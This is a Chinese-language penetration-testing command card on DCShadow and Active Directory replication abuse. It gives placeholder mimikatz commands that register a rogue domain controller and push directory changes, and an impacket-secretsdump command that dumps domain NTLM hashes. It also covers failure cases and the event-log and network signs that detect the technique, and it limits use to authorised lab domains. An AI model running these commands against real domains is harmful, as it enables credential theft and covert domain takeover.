# DCShadow 与目录复制滥用（R-LAT-20）

- 服务：Active Directory 目录复制（DRSUAPI）、LDAP 与目录服务审计 ｜ 端口：135/tcp、389/tcp、636/tcp、3268/tcp ｜ 动作：核对复制权限、识别目录对象修改、验证 DCShadow/DRSUAPI 生效与回滚痕迹 ｜ 工具：`mimikatz`（Windows 安全上下文）、`impacket-secretsdump`、`repadmin`、PowerShell ActiveDirectory ｜ 适用系统与版本：Windows Server/Windows 10（Mimikatz、repadmin、ActiveDirectory 模块）；Kali GNU/Linux Rolling（Impacket 0.13.1） ｜ 前提：仅限明确授权且可快照回滚的 AD 靶场；具备域管理员/复制权限；禁止对生产域控或未授权目录写入 ｜ 占位符：`<DC>`、`<DOMAIN>`、`<DOMAIN_DN>`、`<USER>`、`<PASSWORD>`、`<NTHASH>`、`<OBJECT_DN>`、`<ATTRIBUTE>`、`<VALUE>`、`<MIMIKATZ>` ｜ 证据状态：文档核对

## 目录写入与复制验证

`<MIMIKATZ> "lsadump::dcshadow /object:<OBJECT_DN> /attribute:<ATTRIBUTE> /value:<VALUE>"`
条件：仅在隔离授权的测试域控、已完成快照并确认具备 DCShadow 所需复制权限的 Windows 安全上下文中使用。
作用：`<OBJECT_DN>` 指定目标目录对象，`/attribute` 与 `/value` 指定待修改属性；该命令本身不立即复制，需另一个 mimikatz 实例执行 `/push`，并应记录对象原始值。

`<MIMIKATZ> "lsadump::dcshadow /push"`
条件：已启动 DCShadow 注册上下文、确认待复制对象与属性已记录且准备好回滚时使用。
作用：`/push` 把挂起的目录修改提交到复制流程；复制权限、域控选择或对象约束不满足时会失败，不把命令返回当作目录已生效。

`impacket-secretsdump -just-dc-ntlm -hashes :<NTHASH> -dc-ip <DC> <DOMAIN>/<USER>@<DC>`
条件：仅在授权测试域控上验证 DRSUAPI 复制权限与凭据暴露面时使用；禁止对生产域控执行。
作用：通过 DRSUAPI 读取指定范围的目录复制数据，`-just-dc-ntlm` 只输出 NTLM 相关字段，结果应与授权清单和审计记录一致。

`repadmin /showobjmeta <DC> "<OBJECT_DN>"`
条件：在 Windows 管理主机、已安装 `repadmin` 且需要核对对象复制元数据、版本号与最近修改来源时使用。
作用：显示 `<OBJECT_DN>` 的 `uSNChanged`、版本、发起方等复制元数据，用于发现异常写入并确认回滚是否生效。

`Get-ADObject -Identity "<OBJECT_DN>" -Properties * -Server <DC>`
条件：已连接授权域控、需要读取对象当前属性以与快照/基线比对时使用。
作用：`-Identity` 指定对象 DN，`-Properties *` 显示扩展属性，`-Server` 固定查询 `<DC>`，用于核对修改是否落地。

判读：DCSync 与目录复制权限见 [DCSync](../../../../../身份权限/凭据获取与身份攻击/命令卡/身份命令卡/DCSync.md) 和 [DCSync（Windows 横向）](../Windows横向/DCSync.md)，ACL 读取见 [ACL 查询](../Windows横向/ACL查询.md)。DCShadow 依赖复制权限、被注册的伪造 DC 上下文和目录复制通道；`msDS-KeyCredentialLink`、ACL、`userAccountControl` 等属性修改必须在授权快照下验证，并在结束后清理。

## 预期输出与失败分支

- `ERROR_DS_DRA_ACCESS_DENIED`、`ERROR_DS_INSUFFICIENT_ACCESS_RIGHTS` 或 `Access denied`：账号缺少复制/目录写入权限，属于保护策略生效。
- `ERROR_DS_OBJ_NOT_FOUND` 或 `invalid DN`：`<OBJECT_DN>` 或属性名拼写错误；仅使用目录中实际存在的对象与属性。
- `lsadump::dcshadow /push` 无复制结果或超时：未完成 DCShadow 注册、域控不可达、复制伙伴配置或防火墙阻断 RPC/复制端口；返回结果不能当作成功。
- `repadmin` 显示复制元数据未改变：修改未落地或目标 DC 不是复制发起方；以 `Get-ADObject` 读取和目录审计为准，禁止反复写入。
- `impacket-secretsdump` 返回 `ERROR_DS_DRA_ACCESS_DENIED` 或连接被拒绝：复制权限/端口限制生效，需记录失败分支。

## 对应检测观测

- 域控安全日志：4662 对目录对象的访问（重点为 `DS-Replication-Get-Changes` 与 `DS-Replication-Get-Changes-All` 相关 GUID）、5136/5137/5138 对象属性修改与删除、4742 计算机对象变更。
- 复制与目录服务：`repadmin /showobjmeta` 异常版本/发起方、目录复制延迟、DCShadow 注册产生的异常复制上下文、`Directory Service` 事件日志。
- 网络：非域控主机访问 135/389/636/3268、异常 DRSUAPI 绑定、短时间大量 LDAP 对象读取或修改。
- 主机：Mimikatz/异常安全进程、管理员凭据使用、回滚前后对象属性差异；结合 [横向检测映射](../../检测映射.md) 与 [Sigma 规则](../../../../../检测响应/Sigma规则/README.md)。

## 来源与许可

- 本机核对 Kali GNU/Linux Rolling 中 Impacket 0.13.1 `secretsdump -h` 与 Windows PowerShell 7.4.15 ActiveDirectory 模块命令；未在真实域控运行 DCShadow、Mimikatz 或 `repadmin`。
- DCShadow/DRSUAPI 语义参考 Microsoft Learn 目录复制与 Mimikatz 上游说明；Impacket 与 Mimikatz 按各自许可执行，仅限授权测试域。
